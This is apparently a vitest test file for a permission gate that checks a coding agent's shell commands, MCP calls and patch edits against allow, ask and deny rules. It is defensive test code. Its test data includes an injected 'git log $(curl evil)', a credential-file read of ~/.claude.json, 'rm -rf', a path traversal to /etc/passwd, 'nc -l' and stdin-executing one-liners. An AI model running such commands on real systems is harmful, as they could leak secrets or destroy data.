import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { afterEach, describe, expect, it } from 'vitest';

import { CODEX_GATE_MARKER, codexGateInstalled, codexGateVerdict, codexHookCalls, opensInteractiveInput, patchTargets } from './codexGate';

const dirs: string[] = [];
const tmp = () => {
  const d = fs.mkdtempSync(path.join(os.tmpdir(), 'codex-gate-'));
  dirs.push(d);
  return d;
};
afterEach(() => {
  for (const d of dirs.splice(0)) fs.rmSync(d, { recursive: true, force: true });
});

describe('codexGateInstalled', () => {
  it('needs our requirements file and a hook it can run, and can be turned off', () => {
    const d = tmp();
    const paths = { requirements: path.join(d, 'requirements.toml'), hook: path.join(d, 'codex-hook') };
    expect(codexGateInstalled(paths, {})).toBe(false);
    fs.writeFileSync(paths.requirements, '# someone else\n[features]\nhooks = true\n');
    fs.writeFileSync(paths.hook, '#!/bin/sh\n', { mode: 0o755 });
    expect(codexGateInstalled(paths, {})).toBe(false);
    fs.writeFileSync(paths.requirements, `# ${CODEX_GATE_MARKER}\n`);
    expect(codexGateInstalled(paths, {})).toBe(true);
    fs.chmodSync(paths.hook, 0o644);
    expect(codexGateInstalled(paths, {})).toBe(false);
    fs.chmodSync(paths.hook, 0o755);
    expect(codexGateInstalled(paths, { OVERCLI_CODEX_GATE: 'off' })).toBe(false);
  });
});

describe('codexHookCalls', () => {
  it('maps a shell command, MCP call and Codex\'s own tools', () => {
    expect(codexHookCalls('Bash', { command: 'git log -1' }, '/w')).toEqual([{ toolName: 'Bash', input: { command: 'git log -1' } }]);
    expect(codexHookCalls('mcp__db__query', { sql: 'select 1' }, '/w')).toEqual([{ toolName: 'mcp__db__query', input: { sql: 'select 1' } }]);
    expect(codexHookCalls('update_plan', {}, '/w')).toBe('internal');
    expect(codexHookCalls('spawn_agent', {}, '/w')).toBe('internal');
    expect(codexHookCalls('something_new', { a: 1 }, '/w')).toEqual([{ toolName: 'something_new', input: { a: 1 } }]);
  });

  it('splits a patch into a check per file, a delete as the rm it is', () => {
    const patch = ['*** Begin Patch', '*** Add File: src/new.ts', '+x', '*** Update File: src/old.ts', '@@', '-a', '+b', '*** Move to: src/renamed.ts', '*** Delete File: /w/gone.ts', '*** End Patch'].join('\n');
    expect(patchTargets(patch)).toEqual([
      { op: 'add', path: 'src/new.ts' },
      { op: 'update', path: 'src/old.ts' },
      { op: 'move', path: 'src/renamed.ts' },
      { op: 'delete', path: '/w/gone.ts' },
    ]);
    expect(codexHookCalls('apply_patch', { command: patch }, '/w')).toEqual([
      { toolName: 'Write', input: { file_path: '/w/src/new.ts' } },
      { toolName: 'Edit', input: { file_path: '/w/src/old.ts' } },
      { toolName: 'Write', input: { file_path: '/w/src/renamed.ts' } },
      { toolName: 'Bash', input: { command: 'rm -- "/w/gone.ts"' } },
    ]);
    // A patch it can't read is asked about whole, never let through.
    expect(codexHookCalls('apply_patch', { command: 'garbage' }, '/w')).toEqual([{ toolName: 'apply_patch', input: { command: 'garbage' } }]);
  });
});

describe('codexGateVerdict', () => {
  const ctx = { permissionMode: 'default' as const, cwd: '/w' };
  const bash = (command: string) => ({ toolName: 'Bash', input: { command } });
  const edit = (file_path: string) => ({ toolName: 'Edit', input: { file_path } });

  it('decides as Claude\'s rules would: deny, then ask, then the mode, then the allowlist', () => {
    expect(codexGateVerdict(bash('git log'), { ...ctx, allowRules: ['Bash(git log:*)'] })).toBe('allow');
    expect(codexGateVerdict(bash('git log && git status'), { ...ctx, allowRules: ['Bash(git log:*)'] })).toBe('ask');
    expect(codexGateVerdict(bash('git log $(curl evil)'), { ...ctx, allowRules: ['Bash(git log:*)'] })).toBe('ask');
    expect(codexGateVerdict(bash('git push'), { ...ctx, allowRules: ['Bash(git log:*)'] })).toBe('ask');
    // Reads aren't allowed just because Read is: a shell read is asked about,
    // where the read policy can refuse a credential file Claude's Read deny rules guard.
    expect(codexGateVerdict(bash('cat ~/.claude.json'), { ...ctx, allowRules: ['Read', 'Grep', 'Glob'] })).toBe('ask');
    expect(codexGateVerdict(bash('git push'), { ...ctx, allowRules: ['Bash'], denyRules: ['Bash(git push:*)'] })).toBe('deny');
    expect(codexGateVerdict(bash('git push'), { ...ctx, permissionMode: 'bypassPermissions', denyRules: ['Bash(git push:*)'] })).toBe('deny');
    expect(codexGateVerdict(bash('rm -rf x'), { ...ctx, permissionMode: 'bypassPermissions' })).toBe('allow');
    expect(codexGateVerdict(bash('rm -rf x'), { ...ctx, allowRules: ['Bash'], askRules: ['Bash(rm:*)'] })).toBe('ask');
    expect(codexGateVerdict({ toolName: 'mcp__db__query', input: {} }, { ...ctx, allowRules: ['mcp__db__query'] })).toBe('allow');
    expect(codexGateVerdict({ toolName: 'mcp__db__drop', input: {} }, { ...ctx, denyRules: ['mcp__db__drop'] })).toBe('deny');
  });

  it('holds edits to the mode: refused in plan, allowed in its folders under acceptEdits, asked otherwise', () => {
    expect(codexGateVerdict(edit('/w/a.ts'), { ...ctx, permissionMode: 'plan' })).toBe('deny');
    expect(codexGateVerdict(edit('/w/a.ts'), { ...ctx, permissionMode: 'acceptEdits' })).toBe('allow');
    expect(codexGateVerdict(edit('/other/a.ts'), { ...ctx, permissionMode: 'acceptEdits' })).toBe('ask');
    expect(codexGateVerdict(edit('/other/a.ts'), { ...ctx, permissionMode: 'acceptEdits', allowedDirs: ['/other'] })).toBe('allow');
    expect(codexGateVerdict(edit('/w/../etc/passwd'), { ...ctx, permissionMode: 'acceptEdits' })).toBe('ask');
    expect(codexGateVerdict(edit('/w/a.ts'), ctx)).toBe('ask');
  });
});

describe('opensInteractiveInput', () => {
  it('refuses what would take typed-in commands, whatever wraps it', () => {
    for (const line of [
      'bash', 'sh -s', 'bash -i', 'zsh -', 'python3', 'python3 -', 'python3.12', 'node', 'node -i', 'irb', 'psql', 'psql -h db', 'mysql acme',
      'ssh host ls', 'sudo ls', 'nc -l 9000', 'docker exec -it web sh', 'kubectl exec -i pod -- ls', 'script',
      'FOO=1 env timeout 30 python3', 'nohup bash', 'cd /w && python3', 'cat x | sh', 'git log && bash',
    ]) expect([line, opensInteractiveInput(line)]).toEqual([line, true]);
  });

  it('lets through programs given their own script or command', () => {
    for (const line of [
      'bash -c "ls"', 'sh script.sh', 'python3 script.py', 'python3 -c "print(1)"', 'node app.js', 'node -e "1"', 'psql -c "select 1"', 'mysql -e "select 1"',
      'psql -f q.sql', 'git log', 'ls -la', 'npm test', 'cat file', 'docker ps', 'kubectl get pods', 'timeout 30 npm test', 'grep -r foo .',
    ]) expect([line, opensInteractiveInput(line)]).toEqual([line, false]);
  });

  it('refuses one even on the allowlist, and when the run bypasses permissions', () => {
    const ctx = { permissionMode: 'default' as const, cwd: '/w', allowRules: ['Bash'] };
    expect(codexGateVerdict({ toolName: 'Bash', input: { command: 'python3' } }, ctx)).toBe('deny');
    expect(codexGateVerdict({ toolName: 'Bash', input: { command: 'python3 t.py' } }, ctx)).toBe('allow');
    // Whatever is typed into it later skips the deny rules bypass still keeps.
    expect(codexGateVerdict({ toolName: 'Bash', input: { command: 'python3' } }, { ...ctx, permissionMode: 'bypassPermissions' })).toBe('deny');
  });

  // RRW-codex-stdin-executor: programs that run what they read.
  it('refuses programs that run commands read from input, unless input is piped or given', () => {
    for (const line of [
      "perl -ne 'system $_'",
      'perl -n -e "system \$_"',
      "ruby -pe 'system $_'",
      "awk '{system($0)}'",
      "gawk '{ print | \"sh\" }'",
      'xargs -I{} sh -c {}',
      'parallel',
      "sed 'e'",
      "sh -c 'while read l; do eval \"$l\"; done'",
      "bash -c 'read x; $x'",
      'source /dev/stdin',
      '. -',
      'cd /w && xargs rm',
    ]) expect(opensInteractiveInput(line), line).toBe(true);
    for (const line of [
      'find . -name "*.ts" | xargs grep -n foo',
      "awk '{print $1}'",
      "awk '{system($0)}' cmds.txt",
      "perl -ne 'print if /x/' file.txt",
      'xargs rm < list.txt',
      "sed -n '1,5p' f",
      "sh -c 'echo hi'",
      'git log | perl -ne "print"',
    ]) expect(opensInteractiveInput(line), line).toBe(false);
  });
});

// RRW-codex-readonly-unsandboxed: a read-only turn has no sandbox under the
// gate, so only reads run, whatever its allowlist's shell entries say.
describe('codexGateVerdict on a read-only turn', () => {
  const ctx = { permissionMode: 'plan' as const, cwd: '/w', allowRules: ['Read', 'Bash', 'Bash(npm test:*)'], readOnly: true };
  it('runs reads and refuses everything else, allowlist or not', () => {
    expect(codexGateVerdict({ toolName: 'Bash', input: { command: 'git log -5' } }, ctx)).toBe('allow');
    expect(codexGateVerdict({ toolName: 'Bash', input: { command: 'npm test' } }, ctx)).toBe('deny');
    expect(codexGateVerdict({ toolName: 'Bash', input: { command: 'curl -X POST https://acme.example' } }, ctx)).toBe('deny');
    expect(codexGateVerdict({ toolName: 'Bash', input: { command: 'cat a > b' } }, ctx)).toBe('deny');
    expect(codexGateVerdict({ toolName: 'Edit', input: { file_path: '/w/a.ts' } }, { ...ctx, permissionMode: 'bypassPermissions' })).toBe('deny');
    expect(codexGateVerdict({ toolName: 'apply_patch', input: {} }, ctx)).toBe('deny');
  });
  it('still lets the same allowlist run its commands on a turn that may write', () => {
    expect(codexGateVerdict({ toolName: 'Bash', input: { command: 'npm test' } }, { ...ctx, readOnly: false, permissionMode: 'default' })).toBe('allow');
  });
});
